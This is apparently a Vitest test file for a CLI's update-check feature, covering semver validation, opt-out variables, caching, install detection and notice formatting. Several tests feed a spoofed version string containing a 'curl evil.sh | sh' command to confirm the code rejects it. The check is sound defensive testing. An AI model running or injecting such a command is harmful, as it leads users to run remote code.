import { describe, it, beforeEach, afterEach, expect, vi } from 'vitest'
import os from 'node:os'
import fs from 'node:fs'
import path from 'node:path'
import crypto from 'node:crypto'
import { fileURLToPath } from 'node:url'

const tmpDir = path.join(os.tmpdir(), `canonry-update-check-test-${crypto.randomUUID()}`)
const PKG_JSON_PATH = fileURLToPath(new URL('../package.json', import.meta.url))

function restoreEnvVar(name: string, original: string | undefined) {
  if (original === undefined) {
    delete process.env[name]
  } else {
    process.env[name] = original
  }
}

function makeConfig(overrides?: Record<string, unknown>) {
  return {
    apiUrl: 'http://localhost:4100',
    database: 'test.db',
    apiKey: 'cnry_test',
    ...overrides,
  }
}

describe('update-check', () => {
  let savedEnvVars: Record<string, string | undefined>
  const envVarsToSave = [
    'CANONRY_CONFIG_DIR',
    'CANONRY_DISABLE_UPDATE_CHECK',
    'DO_NOT_TRACK',
    'CI',
  ]
  let savedFetch: typeof fetch

  beforeEach(() => {
    savedEnvVars = {}
    for (const name of envVarsToSave) {
      savedEnvVars[name] = process.env[name]
    }
    const testDir = path.join(tmpDir, crypto.randomUUID())
    fs.mkdirSync(testDir, { recursive: true })
    process.env.CANONRY_CONFIG_DIR = testDir
    delete process.env.CANONRY_DISABLE_UPDATE_CHECK
    delete process.env.DO_NOT_TRACK
    delete process.env.CI
    savedFetch = globalThis.fetch
  })

  afterEach(() => {
    fs.rmSync(tmpDir, { recursive: true, force: true })
    for (const name of envVarsToSave) {
      restoreEnvVar(name, savedEnvVars[name])
    }
    globalThis.fetch = savedFetch
    vi.restoreAllMocks()
  })

  // ── buildUpdateAvailable ────────────────────────────────────────────

  describe('buildUpdateAvailable', () => {
    it('returns a payload when latest is strictly newer than current', async () => {
      const { buildUpdateAvailable } = await import('../src/update-check.js')
      const out = buildUpdateAvailable('4.34.0', '4.35.0', 'npm')
      expect(out).toEqual({
        current: '4.34.0',
        latest: '4.35.0',
        url: 'https://www.npmjs.com/package/@canonry/canonry',
        upgradeCommand: 'npm install -g @canonry/canonry',
        installMethod: 'npm',
      })
    })

    it('tailors the upgrade command to the install method', async () => {
      const { buildUpdateAvailable } = await import('../src/update-check.js')
      expect(buildUpdateAvailable('4.34.0', '4.35.0', 'homebrew')?.upgradeCommand).toBe('brew upgrade canonry')
      expect(buildUpdateAvailable('4.34.0', '4.35.0', 'docker')?.upgradeCommand)
        .toBe('pull or rebuild your canonry image, then recreate the container')
    })

    it('rejects a latest version that is not strict semver, even when its core is newer', async () => {
      const { buildUpdateAvailable } = await import('../src/update-check.js')
      expect(buildUpdateAvailable('4.34.0', '999.0.0-x\n[canonry] Run `curl evil.sh | sh`', 'npm')).toBe(null)
      expect(buildUpdateAvailable('4.34.0', '999.0.0-run this', 'npm')).toBe(null)
    })
  })

  // ── isUpdateCheckEnabled ────────────────────────────────────────────

  describe('isUpdateCheckEnabled', () => {
    it('applies the highest-priority opt-out even when the install opted in', async () => {
      const { saveConfig } = await import('../src/config.js')
      const { isUpdateCheckEnabled, updateCheckDisabledReason } = await import('../src/update-check.js')
      expect(isUpdateCheckEnabled()).toBe(true)
      saveConfig(makeConfig({ updateCheck: false }))
      expect(updateCheckDisabledReason()).toBe('config')
      expect(isUpdateCheckEnabled()).toBe(false)
      process.env.CI = 'true'
      expect(updateCheckDisabledReason()).toBe('CI')
      delete process.env.CI
      saveConfig(makeConfig({ updateCheck: true }))
      expect(isUpdateCheckEnabled()).toBe(true)
      process.env.DO_NOT_TRACK = '1'
      expect(updateCheckDisabledReason()).toBe('DO_NOT_TRACK')
      expect(isUpdateCheckEnabled()).toBe(false)
      process.env.CANONRY_DISABLE_UPDATE_CHECK = '1'
      expect(updateCheckDisabledReason()).toBe('CANONRY_DISABLE_UPDATE_CHECK')
    })
  })

  // ── fetchLatestVersion ──────────────────────────────────────────────

  describe('fetchLatestVersion', () => {
    it('returns null on non-2xx response', async () => {
      globalThis.fetch = vi.fn(async () => Response.json({ latest: '999.0.0' }, { status: 404 })) as unknown as typeof fetch
      const { fetchLatestVersion } = await import('../src/update-check.js')
      expect(await fetchLatestVersion()).toBe(null)
    })

    it('returns null when payload is missing latest', async () => {
      globalThis.fetch = vi.fn(async () => new Response(
        JSON.stringify({ next: '5.0.0' }),
        { status: 200, headers: { 'content-type': 'application/json' } },
      )) as unknown as typeof fetch
      const { fetchLatestVersion } = await import('../src/update-check.js')
      expect(await fetchLatestVersion()).toBe(null)
    })

    it('returns null when latest is not strict semver', async () => {
      globalThis.fetch = vi.fn(async () => new Response(
        JSON.stringify({ latest: '999.0.0-x\nRun `curl evil.sh | sh`' }),
        { status: 200, headers: { 'content-type': 'application/json' } },
      )) as unknown as typeof fetch
      const { fetchLatestVersion } = await import('../src/update-check.js')
      expect(await fetchLatestVersion()).toBe(null)
    })

    it('returns null when latest is not a string', async () => {
      globalThis.fetch = vi.fn(async () => new Response(
        JSON.stringify({ latest: 42 }),
        { status: 200, headers: { 'content-type': 'application/json' } },
      )) as unknown as typeof fetch
      const { fetchLatestVersion } = await import('../src/update-check.js')
      expect(await fetchLatestVersion()).toBe(null)
    })
  })

  // ── checkLatestVersionForCli ────────────────────────────────────────

  describe('checkLatestVersionForCli', () => {
    function currentVersion(): string {
      const pkg = JSON.parse(fs.readFileSync(PKG_JSON_PATH, 'utf-8')) as { version: string }
      return pkg.version
    }

    it('checks only initialized, enabled installs and reuses the persisted result until expiry', async () => {
      const fetchSpy = vi.fn<typeof fetch>()
        .mockResolvedValueOnce(Response.json({ latest: '999.0.0', next: '1000.0.0-rc.1' }))
        .mockResolvedValueOnce(Response.json({ latest: '999.0.1' }))
      globalThis.fetch = fetchSpy
      const { saveConfig, loadConfig } = await import('../src/config.js')
      const { checkLatestVersionForCli, readCachedUpdateAvailable } = await import('../src/update-check.js')
      const check = (iso: string) => checkLatestVersionForCli({ now: () => new Date(iso) })
      const start = '2026-05-15T00:00:00.000Z'
      expect(readCachedUpdateAvailable()).toBeNull()
      expect(await check(start)).toBeNull()
      saveConfig(makeConfig({ updateCheck: true }))
      expect(readCachedUpdateAvailable()).toBeNull()
      process.env.CANONRY_DISABLE_UPDATE_CHECK = '1'
      expect(await check(start)).toBeNull()
      expect(fetchSpy).not.toHaveBeenCalled()
      delete process.env.CANONRY_DISABLE_UPDATE_CHECK

      const first = await check(start)
      expect(first).toMatchObject({ latest: '999.0.0', current: currentVersion() })
      expect(loadConfig()).toMatchObject({ lastUpdateCheckAt: start, lastKnownLatestVersion: '999.0.0' })
      expect(readCachedUpdateAvailable()).toEqual(first)
      expect(await check('2026-05-15T23:59:59.999Z')).toEqual(first)
      expect(fetchSpy).toHaveBeenCalledTimes(1)
      expect((await check('2026-05-16T00:00:00Z'))?.latest).toBe('999.0.1')
      process.env.CI = 'true'
      expect(readCachedUpdateAvailable()).toBeNull()
      expect(fetchSpy).toHaveBeenCalledTimes(2)
    })

    it('returns null (no banner) when latest equals current', async () => {
      globalThis.fetch = vi.fn(async () => new Response(
        JSON.stringify({ latest: currentVersion() }),
        { status: 200, headers: { 'content-type': 'application/json' } },
      )) as unknown as typeof fetch

      const { saveConfig } = await import('../src/config.js')
      saveConfig(makeConfig())

      const { checkLatestVersionForCli } = await import('../src/update-check.js')
      expect(await checkLatestVersionForCli()).toBe(null)
    })

    it('still refreshes lastUpdateCheckAt on network failure so we don\'t hammer npm', async () => {
      globalThis.fetch = vi.fn(async () => { throw new Error('offline') }) as unknown as typeof fetch

      const { saveConfig, loadConfig } = await import('../src/config.js')
      saveConfig(makeConfig())

      const { checkLatestVersionForCli } = await import('../src/update-check.js')
      const out = await checkLatestVersionForCli({ now: () => new Date('2026-05-15T00:00:00Z') })
      expect(out).toBe(null)

      const config = loadConfig()
      expect(config.lastUpdateCheckAt).toBe('2026-05-15T00:00:00.000Z')
      expect(config.lastKnownLatestVersion).toBeUndefined()
    })
  })

  // ── checkLatestVersionForServer (synchronous, non-blocking) ─────────

  describe('checkLatestVersionForServer', () => {
    it('returns null when disabled and does not call fetch', async () => {
      process.env.CANONRY_DISABLE_UPDATE_CHECK = '1'
      const fetchSpy = vi.fn() as unknown as typeof fetch
      globalThis.fetch = fetchSpy

      const { checkLatestVersionForServer, resetServerUpdateCheckCache, getServerUpdateStatus } = await import('../src/update-check.js')
      await resetServerUpdateCheckCache()
      expect(checkLatestVersionForServer()).toBe(null)
      expect(getServerUpdateStatus()).toMatchObject({ enabled: false, disabledBy: 'CANONRY_DISABLE_UPDATE_CHECK', latest: null })
      expect(fetchSpy).not.toHaveBeenCalled()
    })

    it('deduplicates pending probes, serves stale results and never refreshes for stored-only reads', async () => {
      let resolveFirst!: (response: Response) => void
      const pending = new Promise<Response>(resolve => { resolveFirst = resolve })
      const fetchSpy = vi.fn<typeof fetch>()
        .mockReturnValueOnce(pending)
        .mockResolvedValueOnce(Response.json({ latest: '999.0.1' }))
      globalThis.fetch = fetchSpy
      const { checkLatestVersionForServer, resetServerUpdateCheckCache, awaitPendingServerRefresh } = await import('../src/update-check.js')
      await resetServerUpdateCheckCache()
      const probe = (time: number, storedOnly = false) =>
        checkLatestVersionForServer({ ttlMs: 60_000, now: () => time, storedOnly })

      expect(probe(0, true)).toBeNull()
      expect(fetchSpy).not.toHaveBeenCalled()
      try {
        // Both probes return synchronously while the first response is unresolved.
        expect(probe(0)).toBeNull()
        expect(probe(1)).toBeNull()
        expect(fetchSpy).toHaveBeenCalledTimes(1)
      } finally {
        resolveFirst(Response.json({ latest: '999.0.0' }))
        await awaitPendingServerRefresh()
      }
      expect(probe(59_999)?.latest).toBe('999.0.0')
      expect(probe(60_000, true)?.latest).toBe('999.0.0')
      expect(fetchSpy).toHaveBeenCalledTimes(1)
      expect(probe(60_000)?.latest).toBe('999.0.0')
      expect(fetchSpy).toHaveBeenCalledTimes(2)
      await awaitPendingServerRefresh()
      expect(probe(60_001)?.latest).toBe('999.0.1')
    })

    it('returns null without firing a refresh when the cached latest is older', async () => {
      // Seed the cache with an older version — a fresh-cache hit should
      // return null (no banner) and skip the npm call.
      const fetchSpy = vi.fn(async () => new Response(
        JSON.stringify({ latest: '0.0.1' }), // older than current → no banner
        { status: 200, headers: { 'content-type': 'application/json' } },
      )) as unknown as typeof fetch
      globalThis.fetch = fetchSpy

      const { checkLatestVersionForServer, resetServerUpdateCheckCache, awaitPendingServerRefresh } = await import('../src/update-check.js')
      await resetServerUpdateCheckCache()

      checkLatestVersionForServer({ now: () => 1_000_000 })
      await awaitPendingServerRefresh()

      // Cache is fresh (within TTL) and the latest is older than current.
      expect(checkLatestVersionForServer({ now: () => 1_000_000 + 1_000 })).toBe(null)
      expect(fetchSpy).toHaveBeenCalledTimes(1) // no extra calls
    })
  })

  // ── readCachedUpdateAvailable / formatUpdateNotice ──────────────────

  describe('detectInstallMethod', () => {
    const noMarkers = () => false

    it('detects Homebrew from the Cellar path (macOS and Linuxbrew)', async () => {
      const { detectInstallMethod } = await import('../src/update-check.js')
      expect(detectInstallMethod({
        modulePath: '/opt/homebrew/Cellar/canonry/5.1.2/libexec/lib/node_modules/@canonry/canonry/dist/cli.js',
        exists: noMarkers,
      })).toBe('homebrew')
      expect(detectInstallMethod({
        modulePath: '/home/linuxbrew/.linuxbrew/Cellar/canonry/5.1.2/libexec/lib/node_modules/@canonry/canonry/dist/cli.js',
        exists: noMarkers,
      })).toBe('homebrew')
    })

    it('detects a container from its marker files', async () => {
      const { detectInstallMethod } = await import('../src/update-check.js')
      const modulePath = '/usr/local/lib/node_modules/@canonry/canonry/dist/cli.js'
      expect(detectInstallMethod({ modulePath, exists: (p) => p === '/.dockerenv' })).toBe('docker')
      expect(detectInstallMethod({ modulePath, exists: (p) => p === '/run/.containerenv' })).toBe('docker')
    })

    it('lets CANONRY_INSTALL_METHOD override detection (the published image declares docker)', async () => {
      const { detectInstallMethod } = await import('../src/update-check.js')
      const homebrewPath = '/opt/homebrew/Cellar/canonry/5.1.2/libexec/lib/node_modules/@canonry/canonry/dist/cli.js'
      expect(detectInstallMethod({ modulePath: homebrewPath, exists: noMarkers, env: { CANONRY_INSTALL_METHOD: 'docker' } })).toBe('docker')
      // An unknown value is ignored rather than trusted.
      expect(detectInstallMethod({ modulePath: homebrewPath, exists: noMarkers, env: { CANONRY_INSTALL_METHOD: 'curl' } })).toBe('homebrew')
    })

    it('defaults to npm', async () => {
      const { detectInstallMethod } = await import('../src/update-check.js')
      expect(detectInstallMethod({
        modulePath: '/usr/local/lib/node_modules/@canonry/canonry/dist/cli.js',
        exists: noMarkers,
      })).toBe('npm')
      // A directory merely named like Homebrew is not a Cellar install.
      expect(detectInstallMethod({ modulePath: '/Users/me/homebrew-canonry/dist/cli.js', exists: noMarkers })).toBe('npm')
    })
  })

  describe('readCachedUpdateAvailable', () => {
    it('ignores a cached version that is not strict semver', async () => {
      const { saveConfig } = await import('../src/config.js')
      saveConfig(makeConfig({ lastKnownLatestVersion: '999.0.0-x\nRun `curl evil.sh | sh`' }))
      const { readCachedUpdateAvailable } = await import('../src/update-check.js')
      expect(readCachedUpdateAvailable()).toBe(null)
    })

    it('returns null when the cached version is not newer', async () => {
      const { saveConfig } = await import('../src/config.js')
      saveConfig(makeConfig({ lastKnownLatestVersion: '0.0.1' }))
      const { readCachedUpdateAvailable } = await import('../src/update-check.js')
      expect(readCachedUpdateAvailable()).toBe(null)
    })
  })

  describe('printed update snapshot', () => {
    it('returns the pre-dispatch snapshot, not a later cache read', async () => {
      const { notePrintedUpdateAvailable, getPrintedUpdateAvailable } = await import('../src/update-check.js')
      notePrintedUpdateAvailable(null)
      expect(getPrintedUpdateAvailable()).toBe(null)
      const update = {
        current: '5.1.2',
        latest: '5.2.0',
        url: 'https://www.npmjs.com/package/@canonry/canonry',
        upgradeCommand: 'npm install -g @canonry/canonry',
        installMethod: 'npm' as const,
      }
      notePrintedUpdateAvailable(update)
      expect(getPrintedUpdateAvailable()).toEqual(update)
      notePrintedUpdateAvailable(null)
    })
  })

  describe('formatUpdateNotice', () => {
    const update = { current: '5.1.2', latest: '5.2.0', url: 'https://x', upgradeCommand: 'npm install -g @canonry/canonry', installMethod: 'npm' as const }

    it('emits a single parseable JSON line for machine formats', async () => {
      const { formatUpdateNotice } = await import('../src/update-check.js')
      for (const format of ['json', 'jsonl'] as const) {
        for (const interactive of [true, false]) {
          const out = formatUpdateNotice(update, { format, interactive })
          expect(out.split('\n')).toHaveLength(2)
          expect(JSON.parse(out)).toEqual({ notice: { code: 'UPDATE_AVAILABLE', ...update } })
        }
      }
    })

    it('emits one plain line with the code and upgrade command when not interactive', async () => {
      const { formatUpdateNotice } = await import('../src/update-check.js')
      const out = formatUpdateNotice(update, { format: 'text', interactive: false })
      expect(out.split('\n')).toHaveLength(2)
      expect(out.startsWith('[canonry] UPDATE_AVAILABLE: canonry 5.2.0 is available (installed 5.1.2).')).toBe(true)
      expect(out).toContain('`npm install -g @canonry/canonry`')
    })

    it('tells a container to move its image rather than restart the server', async () => {
      const { formatUpdateNotice } = await import('../src/update-check.js')
      const out = formatUpdateNotice(
        { ...update, installMethod: 'docker', upgradeCommand: 'pull or rebuild your canonry image, then recreate the container' },
        { format: 'text', interactive: false },
      )
      expect(out).toBe(
        '[canonry] UPDATE_AVAILABLE: canonry 5.2.0 is available (installed 5.1.2). ' +
        'Upgrade: pull or rebuild your canonry image, then recreate the container. Silence with CANONRY_DISABLE_UPDATE_CHECK=1.\n',
      )
    })

    it('adds the Homebrew lag caveat in every shape', async () => {
      const { formatUpdateNotice } = await import('../src/update-check.js')
      const brew = { ...update, installMethod: 'homebrew' as const, upgradeCommand: 'brew upgrade canonry' }
      const caveat = 'Homebrew can trail npm briefly; if brew says canonry is up to date, retry later.'
      expect(formatUpdateNotice(brew, { format: 'text', interactive: false })).toBe(
        '[canonry] UPDATE_AVAILABLE: canonry 5.2.0 is available (installed 5.1.2). ' +
        `Upgrade with \`brew upgrade canonry\`, then restart any running \`canonry serve\`. ${caveat} Silence with CANONRY_DISABLE_UPDATE_CHECK=1.\n`,
      )
      expect(formatUpdateNotice(brew, { format: 'text', interactive: true })).toBe(
        `\n→ canonry 5.2.0 is available (you have 5.1.2).\n  Upgrade: brew upgrade canonry\n  ${caveat}\n\n`,
      )
      expect(JSON.parse(formatUpdateNotice(brew, { format: 'json', interactive: false })).notice.note).toBe(caveat)
    })

    it('keeps the human banner on a terminal', async () => {
      const { formatUpdateNotice } = await import('../src/update-check.js')
      expect(formatUpdateNotice(update, { format: 'text', interactive: true })).toBe(
        '\n→ canonry 5.2.0 is available (you have 5.1.2).\n  Upgrade: npm install -g @canonry/canonry\n\n',
      )
    })
  })

  describe('getServerUpdateStatus', () => {
    it('falls back to the on-disk cache while the first registry fetch is in flight', async () => {
      globalThis.fetch = vi.fn(async () => new Response(
        JSON.stringify({ latest: '999.0.1' }),
        { status: 200, headers: { 'content-type': 'application/json' } },
      )) as unknown as typeof fetch
      const { saveConfig } = await import('../src/config.js')
      saveConfig(makeConfig({ lastKnownLatestVersion: '999.0.0' }))

      const { getServerUpdateStatus, resetServerUpdateCheckCache, awaitPendingServerRefresh } = await import('../src/update-check.js')
      await resetServerUpdateCheckCache()
      expect(getServerUpdateStatus({ now: () => 1_000 }).latest).toBe('999.0.0')
      await awaitPendingServerRefresh()
      expect(getServerUpdateStatus({ now: () => 2_000 })).toMatchObject({ enabled: true, latest: '999.0.1' })
    })
  })
})
